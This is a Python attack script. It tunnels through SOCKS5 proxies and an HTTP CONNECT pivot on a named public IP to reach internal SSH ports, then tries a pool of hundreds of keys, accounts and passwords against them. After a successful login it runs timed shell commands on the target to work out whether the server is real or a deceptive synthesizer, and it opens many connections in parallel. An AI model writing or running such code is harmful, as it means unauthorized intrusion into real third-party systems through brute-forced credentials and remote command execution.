#!/usr/bin/env python3
"""Intent 9991: chunk-arrival timing discriminator restricted to the only 2 hops
whose SSH KEX -> auth -> nonce exec succeeded in fact #9736 (variant A run
51728306920, commit b3c4b334):

    47.91.29.151:8585     host_key sha256 5895b6d0263b3a901db1849823ab8ded...
    47.238.134.126:9098   host_key sha256 c001c006cad222b23e94d6628ab0ff19...

Fact #9736 left the exec layer adjudicated as a 'nonce-aware stateless
synthesizer' because the *_9424 battery (sleep 3 / sleep 8 inside ONE exec
command) returned all 23 markers in a single chunk after a fixed ~5.25s and
uptime/epoch deltas were 0, while a second exec failed because the synthesizer
closes the channel after a single exec.

Discriminator design (planner hint (b) of fact #9736): since the synthesizer
closes the channel after one exec, the elapsed-time measurement must not rely
on 'sleep 8 then see elapsed ~0'; instead we stream a command whose writes are
spaced by sleep 2 and check whether the BYTES ARRIVE IN SEPARATE CHUNKS with
inter-arrival gaps >= 1.5s or all in a single chunk:

  echo <n>_BEGIN; cat /proc/uptime; date +%s;
  printf '<n>_A\n'; sleep 2; printf '<n>_B\n'; sleep 2; printf '<n>_C\n';
  for i in 1 2 3; do echo <n>_L$i; sleep 2; done;
  echo <n>_TAIL_BEGIN; cat /proc/uptime; date +%s; echo <n>_TAIL_END;
  echo <n>_END

  * real sshd  -> chunks split along the writes: t(A), t(B), t(C), t(L1..L3)
                  are >= 2s apart and uptime/epoch in the TAIL block advance.
  * stateless  -> all markers share one arrival time (single chunk, ~5s fixed)

Immediately after the streaming exec, on the SAME transport (same socket) we
issue a second, short exec ('cat /proc/uptime; date +%s') and record whether
it opens and whether uptime/epoch advance relative to the TAIL block
(exec2 delta > 0).  The single-exec-close behaviour is expected to make this
fail; both outcomes are recorded.

Path: SOCKS5 hop -> 124.64.9.117:8888 -> HTTP CONNECT 127.0.0.1:PORT with the
SSH client banner pre-sent in the same write (same as ssh_probe_9424), then
banner -> KEX -> auth -> streaming exec -> exec2.

Candidate pool unchanged: keys 66 / accounts 76 / passwords 494 (pool_9139.b64).
Hop-synthesis possible (all results limited to 'hop path').

DIRECT_TARGET=127.0.0.1:29622 runs one direct connection without SOCKS/CONNECT
for the local mock_sshd (i9701) smoke test.
"""
import hashlib
import json
import os
import socket
import struct
import sys
import threading
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import ssh_probe as sp  # noqa: E402  (patches paramiko for legacy ssh-rsa/group14-sha1)
import ssh_probe_9424 as m9424  # noqa: E402  (reused: socks5_open/read_server_banner/exec_stream/auth pool)
import paramiko  # noqa: E402

TARGET_IP = "124.64.9.117"
TARGET_PORT = 8888
HOPS = ["47.91.29.151:8585", "47.238.134.126:9098"]
TARGET_PORTS = [22, 2222]

DEADLINE_S = float(os.environ.get("DEADLINE_S", "1200"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "6"))
HEAD_TIMEOUT = float(os.environ.get("HEAD_TIMEOUT", "8"))
BANNER_TIMEOUT = float(os.environ.get("BANNER_TIMEOUT", "6"))
HANDSHAKE_TIMEOUT = float(os.environ.get("HANDSHAKE_TIMEOUT", "8"))
AUTH_BUDGET = float(os.environ.get("AUTH_BUDGET", "8.0"))
EXEC_TIMEOUT = float(os.environ.get("EXEC_TIMEOUT", "30.0"))
BURST_K = int(os.environ.get("BURST_K", "12"))
STAGGER_MS = float(os.environ.get("STAGGER_MS", "5"))
MAX_ACTIVE = int(os.environ.get("MAX_ACTIVE", "96"))
DIRECT_TARGET = os.environ.get("DIRECT_TARGET", "")
# Local mock_sshd (i9701) presents an RSA key and advertises rsa-sha2-* only;
# the real target needs the 9424 FIXED_KEYS.  Override just for the smoke.
_KEYS_OVERRIDE = os.environ.get("KEYS_OVERRIDE", "")
FIXED_KEYS_USE = tuple(_KEYS_OVERRIDE.split(",")) if _KEYS_OVERRIDE else sp.FIXED_KEYS

NONCE = "I9991_%d" % int(time.time())
BASE = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
OUT_JSONL = os.environ.get("OUT_JSONL", os.path.join(BASE, "results_9991.jsonl"))
T0 = time.monotonic()
GLOBAL_DEADLINE = T0 + DEADLINE_S

# Per-hop fixed host keys recorded in fact #9736 (variant A run 51728306920).
KNOWN_REPLAY = {
    "47.91.29.151:8585": "5895b6d0263b3a901db1849823ab8ded2cf59d78ad1c183814fd72ea5523535b",
    "47.238.134.126:9098": "c001c006cad222b23e94d6628ab0ff1999a935839015905180c0660cb5c7e842",
}

LOCK = threading.Lock()
_EMIT_LOCK = threading.Lock()
STATS = {"bursts": 0, "socks_ok": 0, "http_200": 0, "banner_ok": 0,
         "kex_ok": 0, "auth_ok": 0, "nonce_ok": 0,
         "verdicts": {}, "per_hop": {}, "host_keys": {}, "banners": {},
         "errors": {}, "exec2_ok": 0, "exec2_fail": 0}
_active = [0]
_port_cursor = [0]


def utc():
    return time.strftime("%H:%M:%S", time.gmtime())


def emit_row(row):
    compact = dict(row)
    if compact.get("exec_stdout"):
        compact["exec_stdout"] = compact["exec_stdout"][:600]
    if compact.get("exec_chunks") and len(compact["exec_chunks"]) > 60:
        compact["exec_chunks"] = compact["exec_chunks"][:60]
    with _EMIT_LOCK:
        print("J9991 " + json.dumps(compact, ensure_ascii=False)[:9000], flush=True)
    try:
        with open(OUT_JSONL, "a") as f:
            f.write(json.dumps(row, ensure_ascii=False) + "\n")
    except Exception:
        pass


def bump_stats(key, hop=None):
    with LOCK:
        STATS[key] = STATS.get(key, 0) + 1
        if hop:
            p = STATS["per_hop"].setdefault(hop, {})
            p[key] = p.get(key, 0) + 1


def next_port():
    with LOCK:
        v = TARGET_PORTS[_port_cursor[0] % len(TARGET_PORTS)]
        _port_cursor[0] += 1
        return v


def stream_cmd(n):
    # Distinct marker tokens (never a substring of one another) — earlier
    # '_B' was also a substring of '_BEGIN', which corrupted marker timing.
    return (
        "echo %(n)s.MK.START; cat /proc/uptime 2>/dev/null; date +%%s 2>/dev/null; "
        "printf '%(n)s.MK.A\\n'; sleep 2; printf '%(n)s.MK.B\\n'; sleep 2; "
        "printf '%(n)s.MK.C\\n'; "
        "for i in 1 2 3; do echo %(n)s.MK.L$i; sleep 2; done; "
        "echo %(n)s.MK.TAIL1; cat /proc/uptime 2>/dev/null; date +%%s 2>/dev/null; "
        "echo %(n)s.MK.TAIL2; echo %(n)s.MK.END"
    ) % {"n": n}


STREAM_MARKERS = [".MK.START", ".MK.A", ".MK.B", ".MK.C", ".MK.L1", ".MK.L2",
                  ".MK.L3", ".MK.TAIL1", ".MK.TAIL2", ".MK.END"]


def up_cmd(n2):
    return ("echo %s.UP.BEGIN; cat /proc/uptime 2>/dev/null; "
            "date +%%s 2>/dev/null; echo %s.UP.END" % (n2, n2))


def marker_times_by_offset(out_bytes, chunks, tokens):
    """Map each marker token to the arrival time of the CHUNK that contained
    it (chunk times are captured right after recv() returns, so this has no
    stderr-poll delay).  Returns ({token: t}, {token: byte_offset})."""
    bounds = []
    off = 0
    for t, n in (chunks or []):
        bounds.append((off, off + n, t))
        off += n
    times, offs = {}, {}
    for tok in tokens:
        i = out_bytes.find(tok.encode())
        if i < 0:
            continue
        offs[tok] = i
        for a, b, t in bounds:
            if a <= i < b:
                times[tok] = round(t, 3)
                break
        else:
            # token in out beyond recorded chunk bytes -> use last chunk time
            if bounds:
                times[tok] = round(bounds[-1][2], 3)
    return times, offs


def chunk_verdict(mt, chunks, elapsed):
    """Classify the chunk arrival pattern of the streaming exec.

    Primary decision uses ONLY the literal printf markers ('.MK.A', '.MK.B',
    '.MK.C') because a stateless synthesizer may echo literal command strings
    without expanding a shell `for` loop's $i.  The loop markers ('.MK.L1..L3')
    and the TAIL markers are recorded as secondary evidence.

    Real sshd: separate chunks with gaps >= 1.5s.  Stateless synthesizer: all
    markers at one timestamp, <=2 chunks.
    """
    core = [".MK.A", ".MK.B", ".MK.C"]
    loop = [".MK.L1", ".MK.L2", ".MK.L3"]
    have = all(s in mt for s in core)
    v = {"markers_present": have, "loop_markers_present": all(s in mt for s in loop)}

    def d(x, y):
        if x in mt and y in mt:
            return round(mt[y] - mt[x], 3)
        return None

    v["d_AB"] = d(".MK.A", ".MK.B")
    v["d_BC"] = d(".MK.B", ".MK.C")
    v["d_L12"] = d(".MK.L1", ".MK.L2")
    v["d_L23"] = d(".MK.L2", ".MK.L3")
    v["n_chunks"] = len(chunks or [])
    gaps = []
    if chunks:
        gaps = [round(chunks[i + 1][0] - chunks[i][0], 3)
                for i in range(len(chunks) - 1)]
    v["chunk_gaps"] = gaps[:30]
    times = [mt[s] for s in core if s in mt]
    v["marker_spread"] = round(max(times) - min(times), 3) if times else None
    v["chunked_streaming"] = bool(
        have and v["d_AB"] is not None and v["d_BC"] is not None and
        v["d_AB"] >= 1.5 and v["d_BC"] >= 1.5)
    v["single_chunk_same_time"] = bool(
        have and v["marker_spread"] is not None and
        v["marker_spread"] < 0.5 and v["n_chunks"] <= 2)
    v["elapsed"] = elapsed
    if not have:
        v["verdict"] = "no_markers"
    elif v["chunked_streaming"]:
        v["verdict"] = "streaming_chunks"
    elif v["single_chunk_same_time"]:
        v["verdict"] = "single_chunk"
    else:
        v["verdict"] = "partial"
    return v


def _parse_up_epoch(block):
    p = sp._parse_sc_block(block)
    return {"uptime": p.get("uptime"), "epoch": p.get("epoch")}


def do_ssh(hop, sock, banner_initial, port, direct=False, extra=None):
    """From the server SSH banner onward: KEX -> auth -> streaming exec -> exec2."""
    t_start = time.time()
    row = {"intent": 9991, "kind": "chunk", "hop": hop,
           "target_port": port, "ts": utc(), "nonce": NONCE}
    if extra:
        row.update(extra)
    transport = None
    try:
        banner = m9424.read_server_banner(sock, banner_initial, BANNER_TIMEOUT)
        row["t_banner"] = round(time.time() - t_start, 3)
        row["banner_len"] = len(banner)
        row["banner_raw"] = banner[:160].decode("latin1", "replace")
        row["banner_echoed"] = (sp.LOCAL_VERSION.encode() in banner)
        if b"SSH-" not in banner:
            row["kind"] = "no_banner"
            emit_row(row)
            return
        banner_line = ""
        for line in banner.split(b"\n"):
            if line.strip().startswith(b"SSH-"):
                banner_line = line.strip().decode("latin1", "replace")
                break
        row["server_banner"] = banner_line[:120]
        bump_stats("banner_ok", hop)
        with LOCK:
            STATS["banners"].setdefault(banner_line[:120], 0)
            STATS["banners"][banner_line[:120]] += 1

        wrap = sp.BufferedSocket(sock, banner)
        wrap.suppress_banner = True
        transport = paramiko.Transport(wrap)
        transport.banner_timeout = BANNER_TIMEOUT
        transport.handshake_timeout = HANDSHAKE_TIMEOUT
        transport.auth_timeout = HANDSHAKE_TIMEOUT
        sec = transport.get_security_options()
        sec.kex = sp.FIXED_KEX
        sec.key_types = FIXED_KEYS_USE
        sec.ciphers = sp.FIXED_CIPHERS
        sec.digests = sp.FIXED_DIGESTS
        sec.compression = ("none",)
        transport.start_client(timeout=HANDSHAKE_TIMEOUT)
        kend = time.monotonic() + HANDSHAKE_TIMEOUT
        while time.monotonic() < kend:
            if sp.has_remote_key(transport) and transport.local_cipher:
                break
            if not transport.is_active():
                raise RuntimeError("SSH negotiation stopped: %r" %
                                   (transport.get_exception(),))
            time.sleep(0.05)
        else:
            raise TimeoutError("SSH negotiation did not complete")
        key = transport.get_remote_server_key()
        sha = hashlib.sha256(key.asbytes()).hexdigest()
        row["t_kex"] = round(time.time() - t_start, 3)
        row["kex_ok"] = True
        row["remote_version"] = transport.remote_version
        row["host_key_type"] = transport.host_key_type
        row["host_key_sha256"] = sha
        row["cipher"] = transport.local_cipher
        row["matches_replay_key"] = (sha == KNOWN_REPLAY.get(hop))
        bump_stats("kex_ok", hop)

        # --- auth: same rotating pool as 9424 (ctl -> wrong -> cand keys -> passwords)
        aend = time.monotonic() + AUTH_BUDGET
        attempts = 0
        auth_ok = False
        attempted = []
        while time.monotonic() < aend and time.monotonic() < GLOBAL_DEADLINE:
            d = m9424.next_auth()
            if d is None:
                break
            attempts += 1
            t0 = time.time()
            try:
                if d.get("key_text") is not None:
                    kobj = sp._key_obj(d["key_text"])
                    if kobj is None:
                        attempted.append({"kind": d["kind"],
                                          "key": d.get("key_id"),
                                          "account": d["account"],
                                          "error": "key_parse_failed"})
                        continue
                    transport.auth_publickey(d["account"], kobj)
                else:
                    transport.auth_password(d["account"], d["password"])
                auth_ok = bool(transport.is_authenticated())
                attempted.append({"kind": d["kind"], "account": d["account"],
                                  "key": d.get("key_id"), "ok": auth_ok,
                                  "dt": round(time.time() - t0, 3)})
                if auth_ok:
                    row["auth_kind"] = d["kind"]
                    row["auth_account"] = d["account"]
                    row["auth_key"] = d.get("key_id")
                    break
            except paramiko.AuthenticationException as exc:
                attempted.append({"kind": d["kind"], "account": d["account"],
                                  "key": d.get("key_id"), "ok": False,
                                  "auth_err": str(exc)[:60],
                                  "dt": round(time.time() - t0, 3)})
                if transport.is_authenticated():
                    auth_ok = True
                    row["auth_kind"] = d["kind"]
                    row["auth_account"] = d["account"]
                    break
            except Exception as exc:
                attempted.append({"kind": d["kind"], "account": d["account"],
                                  "key": d.get("key_id"),
                                  "error": "%s: %s" % (type(exc).__name__,
                                                       str(exc)[:80]),
                                  "dt": round(time.time() - t0, 3)})
                break
        row["auth_attempts"] = attempts
        row["auth_tried_tail"] = attempted[-6:]
        row["authenticated"] = auth_ok
        if not auth_ok:
            row["kind"] = "kex_no_auth"
            emit_row(row)
            return
        bump_stats("auth_ok", hop)
        row["t_auth"] = round(time.time() - t_start, 3)

        # --- streaming chunk-timing exec (ONE channel) --------------------
        n = "%s_%s_%d" % (NONCE, hop.split(":")[0].replace(".", "_"), port)
        n = n.replace(":", "_")
        cmd = stream_cmd(n)
        markers = [n + s for s in STREAM_MARKERS]
        t_budget = min(EXEC_TIMEOUT, max(4.0, GLOBAL_DEADLINE - time.monotonic()))
        bow = m9424.exec_stream(transport, cmd, timeout=t_budget,
                                markers=markers, open_timeout=3.0, retries=1)
        row["exec_rc"] = bow.get("rc")
        row["exec_stdout"] = (bow.get("out") or "")[:6000]
        row["exec_stderr"] = (bow.get("err") or "")[:300]
        row["exec_len"] = bow.get("chunks_total")
        row["exec_elapsed"] = bow.get("elapsed")
        row["exec_first_byte_t"] = bow.get("first_byte_t")
        row["exec_exit_status_ready"] = bow.get("exit_status_ready")
        row["exec_closed"] = bow.get("closed")
        row["exec_eof"] = bow.get("eof")
        row["exec_error"] = bow.get("error")
        row["exec_chunks"] = bow.get("chunks")[:80]
        out = bow.get("out") or ""
        out_bytes = out.encode("utf-8", "replace")
        # Marker arrival times from CHUNK byte offsets (no stderr-poll delay).
        mt_full, marker_offs = marker_times_by_offset(
            out_bytes, bow.get("chunks"), [n + s for s in STREAM_MARKERS])
        mt = {k.replace(n, ""): v for k, v in mt_full.items()}
        row["marker_times"] = mt
        row["marker_times_stream_poll"] = {
            k.replace(n, ""): round(v, 3)
            for k, v in (bow.get("marker_times") or {}).items()}
        row["marker_offsets"] = {k.replace(n, ""): v
                                for k, v in marker_offs.items()}
        row["chunks_head"] = (bow.get("chunks") or [])[:40]
        row["nonce_seen"] = n in out
        if row["nonce_seen"]:
            bump_stats("nonce_ok", hop)
        row["t_exec"] = round(time.time() - t_start, 3)

        head_blk = m9424.section(out, n + ".MK.START", n + ".MK.A")
        tail_blk = m9424.section(out, n + ".MK.TAIL1", n + ".MK.TAIL2")
        hb = _parse_up_epoch(head_blk)
        tb = _parse_up_epoch(tail_blk)
        row["up_before"] = hb["uptime"]
        row["ep_before"] = hb["epoch"]
        row["up_tail"] = tb["uptime"]
        row["ep_tail"] = tb["epoch"]
        if hb["uptime"] is not None and tb["uptime"] is not None:
            row["uptime_delta_in_exec"] = round(tb["uptime"] - hb["uptime"], 2)
        else:
            row["uptime_delta_in_exec"] = None
        if hb["epoch"] is not None and tb["epoch"] is not None:
            row["epoch_delta_in_exec"] = tb["epoch"] - hb["epoch"]
        else:
            row["epoch_delta_in_exec"] = None

        verd = chunk_verdict(mt, bow.get("chunks"), bow.get("elapsed"))
        row["chunk_verdict"] = verd
        with LOCK:
            STATS["verdicts"][verd["verdict"]] = \
                STATS["verdicts"].get(verd["verdict"], 0) + 1

        # --- exec2 immediately after: uptime/epoch re-query on SAME socket -
        n2 = n + ".UP2"
        t_e2 = time.monotonic()
        try:
            row["transport_active_before_exec2"] = bool(transport.is_active())
            bow2 = m9424.exec_stream(transport, up_cmd(n2),
                                     timeout=min(EXEC_TIMEOUT,
                                                 max(3.0, GLOBAL_DEADLINE - time.monotonic())),
                                     markers=[n2 + ".UP.BEGIN", n2 + ".UP.END"],
                                     open_timeout=3.0, retries=1)
            row["exec2_rc"] = bow2.get("rc")
            row["exec2_len"] = bow2.get("chunks_total")
            row["exec2_elapsed"] = bow2.get("elapsed")
            row["exec2_stdout"] = (bow2.get("out") or "")[:400]
            row["exec2_error"] = bow2.get("error")
            row["exec2_closed"] = bow2.get("closed")
            row["exec2_exit_status_ready"] = bow2.get("exit_status_ready")
            o2 = bow2.get("out") or ""
            ub2 = _parse_up_epoch(m9424.section(o2, n2 + ".UP.BEGIN",
                                                n2 + ".UP.END"))
            row["exec2_uptime"] = ub2["uptime"]
            row["exec2_epoch"] = ub2["epoch"]
            if ub2["uptime"] is not None and tb["uptime"] is not None:
                row["exec2_uptime_delta"] = round(ub2["uptime"] - tb["uptime"], 2)
            else:
                row["exec2_uptime_delta"] = None
            if ub2["epoch"] is not None and tb["epoch"] is not None:
                row["exec2_epoch_delta"] = ub2["epoch"] - tb["epoch"]
            else:
                row["exec2_epoch_delta"] = None
            row["exec2_delta_positive"] = bool(
                (row["exec2_uptime_delta"] is not None and
                 row["exec2_uptime_delta"] > 0) or
                (row["exec2_epoch_delta"] is not None and
                 row["exec2_epoch_delta"] > 0))
            if bow2.get("error"):
                row["exec2_ok"] = False
                bump_stats("exec2_fail", hop)
            else:
                row["exec2_ok"] = True
                bump_stats("exec2_ok", hop)
        except Exception as exc:
            row["exec2_error"] = "%s: %s" % (type(exc).__name__, str(exc)[:120])
            row["exec2_ok"] = False
            bump_stats("exec2_fail", hop)
        row["exec2_wall"] = round(time.monotonic() - t_e2, 3)

        row["kind"] = "kex_exec_chunk"
        emit_row(row)
    except Exception as exc:
        row["kind"] = "error"
        row["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:160])
        with LOCK:
            STATS["errors"][type(exc).__name__] = \
                STATS["errors"].get(type(exc).__name__, 0) + 1
        emit_row(row)
    finally:
        try:
            if transport is not None:
                transport.close()
        except Exception:
            pass
        try:
            sock.close()
        except Exception:
            pass
        with LOCK:
            _active[0] = max(0, _active[0] - 1)


def run_window(hop, sock):
    port = next_port()
    t_start = time.time()
    row = {"intent": 9991, "kind": "window", "hop": hop,
           "target_port": port, "ts": utc(), "nonce": NONCE}
    try:
        header = ("CONNECT 127.0.0.1:%d HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
                  "Proxy-Connection: keep-alive\r\n\r\n" % (port, port)).encode()
        presend = (sp.LOCAL_VERSION + "\r\n").encode()
        sock.sendall(header + presend)
        row["presend_bytes"] = len(header) + len(presend)
        sock.settimeout(HEAD_TIMEOUT)
        buf = b""
        end = time.time() + HEAD_TIMEOUT
        while b"\r\n\r\n" not in buf and len(buf) < 65536 and time.time() < end:
            sock.settimeout(max(0.05, end - time.time()))
            try:
                c = sock.recv(4096)
            except (socket.timeout, TimeoutError):
                break
            except OSError:
                break
            if not c:
                break
            buf += c
        row["t_head"] = round(time.time() - t_start, 3)
        head, sep, rest = buf.partition(b"\r\n\r\n")
        row["head_first"] = (head.split(b"\r\n", 1)[0].decode("latin1", "replace")[:120]
                             if head else "")
        if not sep:
            row["kind"] = "no_head"
            row["head_len"] = len(buf)
            bump_stats("socks_ok", hop)
            emit_row(row)
            return
        if b" 200" not in head.split(b"\r\n", 1)[0]:
            row["kind"] = "non200"
            bump_stats("socks_ok", hop)
            emit_row(row)
            return
        bump_stats("http_200", hop)
        row["rest_len"] = len(rest)
        do_ssh(hop, sock, rest, port, extra=None)
    except Exception as exc:
        row["kind"] = "error"
        row["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:160])
        with LOCK:
            STATS["errors"][type(exc).__name__] = \
                STATS["errors"].get(type(exc).__name__, 0) + 1
        emit_row(row)
        try:
            sock.close()
        except Exception:
            pass
        with LOCK:
            _active[0] = max(0, _active[0] - 1)


def hop_worker(hop):
    while time.monotonic() < GLOBAL_DEADLINE:
        with LOCK:
            STATS["bursts"] += 1
            STATS["per_hop"].setdefault(hop, {"bursts": 0})
            STATS["per_hop"][hop]["bursts"] += 1
        with LOCK:
            if _active[0] >= MAX_ACTIVE:
                time.sleep(0.05)
                continue
        opened = [None] * BURST_K

        def try_open(slot):
            try:
                if STAGGER_MS:
                    time.sleep((slot * STAGGER_MS) / 1000.0)
                opened[slot] = m9424.socks5_open(hop)
            except Exception:
                pass

        ths = [threading.Thread(target=try_open, args=(i,), daemon=True)
               for i in range(BURST_K)]
        for t in ths:
            t.start()
        for t in ths:
            t.join(timeout=OUTER_TIMEOUT + 4)
        got = [s for s in opened if s is not None]
        if got:
            for s in got:
                with LOCK:
                    _active[0] += 1
                t = threading.Thread(target=run_window, args=(hop, s),
                                     daemon=True)
                t.start()
            time.sleep(0.03)
        else:
            time.sleep(0.08)


def summarize():
    recs = []
    try:
        for line in open(OUT_JSONL):
            try:
                recs.append(json.loads(line))
            except Exception:
                pass
    except Exception:
        pass
    winners = [r for r in recs if r.get("kind") == "kex_exec_chunk"]
    sample = []
    for r in winners[:16]:
        sample.append({
            "hop": r.get("hop"), "port": r.get("target_port"),
            "server_banner": r.get("server_banner"),
            "host_key_sha256": r.get("host_key_sha256"),
            "matches_replay_key": r.get("matches_replay_key"),
            "auth_kind": r.get("auth_kind"), "auth_account": r.get("auth_account"),
            "auth_attempts": r.get("auth_attempts"),
            "nonce_seen": r.get("nonce_seen"),
            "exec_len": r.get("exec_len"), "exec_elapsed": r.get("exec_elapsed"),
            "exec_first_byte_t": r.get("exec_first_byte_t"),
            "exec_error": r.get("exec_error"),
            "marker_times": r.get("marker_times"),
            "chunk_verdict": r.get("chunk_verdict"),
            "up_before": r.get("up_before"), "up_tail": r.get("up_tail"),
            "ep_before": r.get("ep_before"), "ep_tail": r.get("ep_tail"),
            "uptime_delta_in_exec": r.get("uptime_delta_in_exec"),
            "epoch_delta_in_exec": r.get("epoch_delta_in_exec"),
            "exec2_ok": r.get("exec2_ok"), "exec2_error": r.get("exec2_error"),
            "exec2_len": r.get("exec2_len"),
            "exec2_uptime": r.get("exec2_uptime"),
            "exec2_epoch": r.get("exec2_epoch"),
            "exec2_uptime_delta": r.get("exec2_uptime_delta"),
            "exec2_epoch_delta": r.get("exec2_epoch_delta"),
            "exec2_delta_positive": r.get("exec2_delta_positive"),
        })
    summary = {
        "intent": 9991, "nonce": NONCE, "hops": HOPS,
        "target_ports": TARGET_PORTS, "stats": STATS,
        "records": len(recs), "kex_exec_chunk_rows": len(winners),
        "sample": sample,
    }
    print("SUMMARY_9991 " + json.dumps(summary, ensure_ascii=False)[:30000],
          flush=True)
    try:
        with open(os.path.join(BASE, "summary_9991.json"), "w") as f:
            json.dump(summary, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


def direct_run(target):
    """Local smoke: connect directly to host:port and run the same do_ssh path.

    The real-hop path pre-sends the client banner (needed inside the short 8888
    window) and, in variant-A code (b3c4b33), paramiko also emits its own banner
    (BufferedSocket.send override reverted) -> two SSH- lines, which the real
    target tolerates but paramiko's mock server rejects ('Invalid packet
    blocking').  So the direct smoke skips the pre-send (DIRECT_PRESEND=1 to
    exercise it against a tolerant listener)."""
    host, port = target.rsplit(":", 1)
    port = int(port)
    sock = socket.create_connection((host, port), timeout=OUTER_TIMEOUT)
    if os.environ.get("DIRECT_PRESEND", "0") == "1":
        try:
            sock.sendall((sp.LOCAL_VERSION + "\r\n").encode())
        except Exception:
            pass
    with LOCK:
        _active[0] += 1
    do_ssh("direct:" + target, sock, b"", port, direct=True,
           extra={"direct_target": target})


def main():
    info = m9424.build_auth_pairs()
    print("START9991 " + json.dumps({
        "nonce": NONCE, "deadline_s": DEADLINE_S, "hops": HOPS,
        "target_ports": TARGET_PORTS, "burst_k": BURST_K,
        "outer_timeout": OUTER_TIMEOUT, "head_timeout": HEAD_TIMEOUT,
        "banner_timeout": BANNER_TIMEOUT, "handshake_timeout": HANDSHAKE_TIMEOUT,
        "auth_budget": AUTH_BUDGET, "exec_timeout": EXEC_TIMEOUT,
        "out": OUT_JSONL, "pool": info,
        "direct_target": DIRECT_TARGET, "ts": utc()}, ensure_ascii=False),
        flush=True)
    if DIRECT_TARGET:
        direct_run(DIRECT_TARGET)
        print("I9991_DONE", flush=True)
        return
    threads = [threading.Thread(target=hop_worker, args=(hp,), daemon=True)
               for hp in HOPS]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=max(1.0, GLOBAL_DEADLINE - time.monotonic() + 10))
    summarize()
    print("I9991_DONE", flush=True)


if __name__ == "__main__":
    main()
